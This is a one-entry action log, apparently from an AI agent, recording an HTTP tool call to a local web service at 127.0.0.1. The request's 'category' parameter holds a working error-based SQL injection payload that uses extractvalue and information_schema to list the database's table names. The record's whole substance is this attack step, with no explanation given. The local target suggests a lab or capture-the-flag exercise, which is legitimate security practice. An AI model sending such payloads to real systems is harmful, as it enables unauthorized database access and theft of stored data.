# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"query":{"category":"Tech' AND extractvalue(1,concat(0x7e,(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database())))-- -"},"regexp-match":"XPATH|Error","timeout":10,"url":"http://127.0.0.1:32838/"},"identifier":"err_tables"}
```

